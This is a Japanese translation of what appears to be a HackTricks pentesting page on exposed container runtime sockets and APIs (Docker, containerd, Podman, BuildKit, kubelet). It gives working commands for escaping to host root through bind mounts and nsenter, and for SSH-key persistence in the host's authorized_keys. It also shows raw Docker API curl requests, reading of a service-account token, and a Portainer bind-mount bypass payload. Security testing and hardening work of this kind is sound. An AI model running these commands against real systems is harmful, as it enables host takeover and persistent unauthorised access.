# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>ランタイム API とデーモンの公開

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

実際のコンテナ侵害の多くは、名前空間の脱出から始まるわけではありません。ランタイムのコントロールプレーンへのアクセスから始まります。ワークロードが、マウントされた Unix ソケットまたは公開された TCP リスナー経由で `dockerd`、`containerd`、CRI-O、Podman、kubelet と通信できる場合、攻撃者は、より高い権限を持つ新しいコンテナの作成を要求したり、ホストのファイルシステムをマウントしたり、ホストの名前空間に参加したり、機密性の高いノード情報を取得したりできる可能性があります。このような場合、実際のセキュリティ境界はランタイム API であり、これを侵害することは実質的にホストを侵害するのと同じです。

このため、ランタイムソケットの公開は、カーネルの保護とは分けて記録する必要があります。通常の seccomp、ケイパビリティ、MAC による制限が適用されたコンテナでも、`/var/run/docker.sock` または `/run/containerd/containerd.sock` が内部にマウントされていれば、API を 1 回呼び出すだけでホストが侵害される可能性があります。現在のコンテナのカーネル分離が設計どおりに機能していても、ランタイム管理プレーンは完全に露出したままかもしれません。

## <span class="translation-source-anchor" id="daemon-access-models"></span>デーモンへのアクセスモデル

Docker Engine は従来、ローカルの Unix ソケット `unix:///var/run/docker.sock` を通じて、特権 API を公開しています。従来は、`tcp://0.0.0.0:2375` などの TCP リスナーや、TLS で保護された `2376` のリスナーを通じて、リモートからも公開されていました。強力な TLS とクライアント認証を使わずにデーモンをリモート公開すると、実質的に Docker API がリモートの root インターフェースになります。

containerd、CRI-O、Podman、kubelet も、同様に影響の大きい攻撃対象領域を公開します。名称やワークフローは異なりますが、仕組みは同じです。インターフェースを通じて呼び出し元がワークロードを作成したり、ホストのパスをマウントしたり、認証情報を取得したり、実行中のコンテナを変更したりできるなら、それは特権管理チャネルであり、それに応じた取り扱いが必要です。

コンテナ管理用の Web UI も、ローカルアカウントにソケットへの直接アクセスを許可することなく、同じ境界を露出させる可能性があります。たとえば、[Portainer の issue #493](https://github.com/portainer/portainer/issues/493) では、旧式の 1.11.1 ビルドにおいて、認証なしで管理者パスワードをリセットできる問題が報告されています。ローカルからアクセス可能な UI は、調査の手がかりとしてのみ扱ってください。インストールされているビルドと認証の挙動、実際に管理者権限を行使できるか、またその UI が管理するエンドポイントで、書き込み可能なホストのバインドマウントを使ってコンテナを作成できるかを確認してください。[Portainer のドキュメント](https://docs.portainer.io/admin/environments/add/docker/socket)によると、ソケットを使った管理には Docker ソケットへのアクセスが必要です。rootless または制限付きのエンドポイントでは、ホストへの影響が異なります。プロセス名、ポート、バージョン文字列だけから、認証上の欠陥やホストの root 権限へのアクセスを推測しないでください。

確認すべき一般的なローカルパスは次のとおりです。

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

古いスタックや、より特殊なスタックでは、`dockershim.sock`、`frakti.sock`、`rktlet.sock` などのエンドポイントが公開されている場合もあります。これらは現代の環境ではあまり一般的ではありませんが、通常のアプリケーション用ソケットではなく、ランタイム制御用のインターフェースであるため、見つかった場合は同様に慎重に扱う必要があります。

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>管理プロキシで同等の Docker API マウント形式を検証する

管理 UI では、ホストのバインドマウントは禁止しながら、コンテナの作成を許可できる場合があります。`HostConfig.Binds` の文字列と `HostConfig.Mounts` オブジェクトは、どちらも Docker API 経由でバインドマウントを要求できます。Portainer のコンテナ作成プロキシは `Binds` をチェックしていましたが、`Type: "bind"` を含む `Mounts` エントリーを見落としていました。コンテナ作成権限を持つ認証済みの非管理者は、バインドマウントの制限があっても、代替フィールドを使うことができました。<sup>[[3]](#references)[[4]](#references)</sup>該当するリクエストボディの一部は次のとおりです。<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

影響を受けるプロキシがリクエストを受け入れると、デーモンは自身の権限でソースをマウントします。読み書き可能なマウントでは、ホストのファイルがコンテナから見える可能性があります。これはプロキシの認可の不備であり、Docker デーモンへの未認証アクセスではありません。プロキシのバインドマウント制限を評価する際は、両方の API 形式をテストしてください。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>リモートアクセスの保護

デーモンをローカルソケットの外部に公開する必要がある場合は、TLS で接続を保護し、できれば相互認証を使用して、デーモンがクライアントを、クライアントがデーモンをそれぞれ検証できるようにしてください。利便性のために Docker デーモンを平文 HTTP で公開する古い慣習は、コンテナ管理における最も危険な過ちのひとつです。API の機能が強力なため、特権コンテナを直接作成できてしまうからです。

以前よく使われていた Docker の設定パターンは次のようなものでした。

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

systemd ベースのホストでは、デーモンとの通信に `fd://` が使われることもあります。これは、プロセスがソケットを直接バインドするのではなく、systemd から事前に開かれたソケットを引き継ぐことを意味します。重要なのは正確な構文ではなく、セキュリティ上の影響です。デーモンが厳格な権限設定のローカルソケット以外でリッスンした時点で、通信の保護とクライアント認証は、任意の強化策ではなく必須になります。

## <span class="translation-source-anchor" id="abuse"></span>悪用

ランタイムソケットが存在する場合は、それがどのソケットなのか、対応するクライアントがあるか、生の HTTP または gRPC でアクセスできるかを確認してください。

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

これらのコマンドを使うと、存在しないパス、マウントされているがアクセスできないソケット、稼働中の特権 API を区別できます。クライアントが動作する場合、次に確認すべきなのは、その API で新しいコンテナを起動する際にホストのバインドマウントやホストの名前空間共有を指定できるかどうかです。

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>クライアントがインストールされていない場合

`docker`、`podman`、その他の使いやすい CLI がないからといって、ソケットが安全とは限りません。Docker Engine は Unix ソケット上で HTTP を使用し、Podman は `podman system service` を通じて Docker 互換 API と Libpod ネイティブ API の両方を公開します。そのため、`curl` しかない最小限の環境でも、デーモンを操作できる場合があります。

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

`open_basedir` によって制限された PHP コード実行では、PHP プロセスに OS 上の接続権限がある場合、[Unix ソケット接続は別経路として利用できます](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir)。

通常のクライアントバイナリは削除されている一方で、管理ソケットはマウントされたままになっていることがあるため、これは侵害後の調査で重要です。Podman ホストでは、価値の高いパスが rootful と rootless のデプロイで異なる点に注意してください。rootful サービスインスタンスでは `unix:///run/podman/podman.sock`、rootless では `unix://$XDG_RUNTIME_DIR/podman/podman.sock` です。

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>完全な例：Dockerソケットからホストのroot権限を取得する

`docker.sock`にアクセスできる場合、典型的な脱出方法は、ホストのルートファイルシステムをマウントした新しいコンテナを起動し、その中で`chroot`を実行することです。

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

これにより、Dockerデーモンを介してホスト上で直接root権限でコマンドを実行できます。影響はファイルの読み取りにとどまりません。新しいコンテナ内に入った攻撃者は、ホスト上のファイルを改変したり、認証情報を窃取したり、永続化の仕組みを仕込んだり、追加の特権ワークロードを起動したりできます。

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>完全な例：Dockerソケットからホストの名前空間にアクセスする

ファイルシステムだけにアクセスするのではなく、名前空間への侵入を選ぶ場合：

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

この方法では、現在のコンテナを悪用するのではなく、ホストの名前空間を明示的に公開する新しいコンテナを作成するようランタイムに要求して、ホストに到達します。

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Dockerソケットを使った永続化パターン

ランタイム制御は、一度きりのシェル実行ではなく、永続化にも利用できます。一般的な手順は、ホストのマウントを持つヘルパーコンテナを作成し、マウントしたホストファイルシステムに許可されたアクセス情報や起動時フックを書き込み、ホストがそれを読み込むことを確認することです。

例：

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

実証したい内容に応じて、同じ手法をsystemdユニット、cronの設定ファイル、アプリケーションの起動ファイル、SSHキーに適用できます。重要なのは、永続化の変更が、元のコンテナ内で追加の権限を得るのではなく、ランタイムデーモンが持つホストレベルのファイルシステム権限を通じて行われる点です。

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Docker APIを直接使ったヘルパーへのピボット

Docker CLIがない場合でも、Unixソケット上のHTTPを介して、同じホストマウント付きヘルパーの流れを実行できます。一般的な手順は、APIを確認し、ホストバインドマウント付きのヘルパーコンテナを作成して起動し、execインスタンスを作成してから、そのexecを開始することです。

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

最後の`/exec/<id>/start`リクエストは返されたexec IDによって異なりますが、セキュリティ上の要点は具体的なJSONのやり取りとは無関係です。root権限で動作するDockerデーモンのAPIにアクセスできれば、より強力なヘルパーワークロードを要求できます。

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>完全な例：containerdソケット

マウントされた`containerd`ソケットも、たいてい同じくらい危険です。<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Dockerに似たクライアントが使える場合、`ctr`より`nerdctl`のほうが便利なことがあります。`--privileged`、`--pid=host`、`-v`など、なじみのあるフラグを使えるためです。

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

ここでも影響はホストの侵害です。Docker専用ツールがなくても、別のランタイムAPIから同じ管理権限を得られる可能性があります。Kubernetesノードでは、CRIエンドポイントと直接通信する`crictl`だけでも、偵察やコンテナ操作に十分な場合があります。

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKitソケット

`buildkitd`は、「単なるビルドバックエンド」と考えられがちなため見落とされやすいものの、デーモンは依然として特権を持つ制御プレーンです。アクセス可能な`buildkitd.sock`があると、攻撃者は任意のビルド手順を実行し、ワーカーの機能を調べ、侵害された環境のローカルコンテキストを使用し、デーモンで許可されている場合は、`network.host`や`security.insecure`などの危険なエンタイトルメントを要求できます。

最初に試すとよい操作：

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

デーモンがビルドリクエストを受け付ける場合は、insecureエンタイトルメントが利用できるか確認します。

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

具体的な影響はデーモンの設定によって異なりますが、エンタイトルメントが緩く設定されたroot権限のBuildKitサービスは、無害な開発者向けの便利機能ではありません。特にCIランナーや共有ビルドノードでは、価値の高い管理用インターフェースとして扱ってください。

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>TCP経由のKubelet API

kubeletはコンテナランタイムではありませんが、ノード管理プレーンの一部であり、信頼境界の議論で同じ領域に含まれることがよくあります。kubeletのセキュアポート`10250`にワークロードから到達できる場合や、ノードの認証情報、kubeconfig、プロキシ権限が漏えいした場合、攻撃者はPodを列挙したり、ログを取得したり、Kubernetes APIサーバーのアドミッション経路に一切触れることなく、ノード上のコンテナでコマンドを実行したりできる可能性があります。

まずは手軽な探索から始めましょう。

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

kubeletまたはAPIサーバーのプロキシ経路で`exec`が許可されている場合、WebSocket対応クライアントを使うと、ノード上の別のコンテナでコードを実行できてしまいます。そのため、`nodes/proxy`に`get`権限しかなくても、見た目以上に危険です。このリクエストは、コマンドを実行するkubeletエンドポイントにも到達でき、kubeletとのこうした直接的なやり取りは通常のKubernetes監査ログには記録されません。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらのチェックの目的は、コンテナから、信頼境界の外にあるべき管理プレーンに到達できるかどうかを確認することです。

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

注目すべき点：

- ランタイムソケットのマウントは、単なる情報漏えいではなく、通常は直接的な管理操作手段となります。
- TLSなしで`2375`をリッスンしているTCPポートは、リモートからの侵害につながる状態と見なすべきです。
- `DOCKER_HOST`などの環境変数から、ワークロードがホストのランタイムと通信するよう意図的に設計されていることが分かる場合があります。

## <span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| ランタイム／プラットフォーム | デフォルトの状態 | デフォルトの動作 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Docker Engine | デフォルトではローカルUnixソケット | `dockerd`はローカルソケットでリッスンし、デーモンは通常root権限で動作する | `/var/run/docker.sock`のマウント、`tcp://...:2375`の公開、`2376`でのTLSの不備または未設定 |
| Podman | デフォルトではデーモンレスCLI | 通常のローカル利用では、長時間稼働する特権デーモンは不要です。ただし、`podman system service`が有効な場合、APIソケットが公開されることがあります | `podman.sock`の公開、サービスの広範な実行、rootfulでのAPI利用 |
| containerd | ローカルの特権ソケット | ローカルソケットを介して公開され、通常は上位レベルのツールによって利用される管理API | `containerd.sock`のマウント、`ctr`や`nerdctl`への広範なアクセス、特権名前空間の公開 |
| CRI-O | ローカルの特権ソケット | CRIエンドポイントは、ノードローカルの信頼されたコンポーネント向けです | `crio.sock`のマウント、信頼されていないワークロードへのCRIエンドポイントの公開 |
| Kubernetes kubelet | ノードローカルの管理API | kubeletをPodから広範に到達可能な状態にすべきではありません。認証・認可の設定によっては、アクセスによりPodの状態、認証情報、実行機能が露出する可能性があります | kubeletソケットまたは証明書のマウント、kubelet認証の不備、ホストネットワーキングと到達可能なkubeletエンドポイントの組み合わせ |



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [containerdソケットの悪用 パート1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes APIサーバーのバイパスに伴うリスク](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainerの注意喚起 - HostConfig.Mountsによるバインドマウント制限の回避](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - 仮想化セキュリティ：ESXiとProxmoxにおけるランサムウェア事例](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
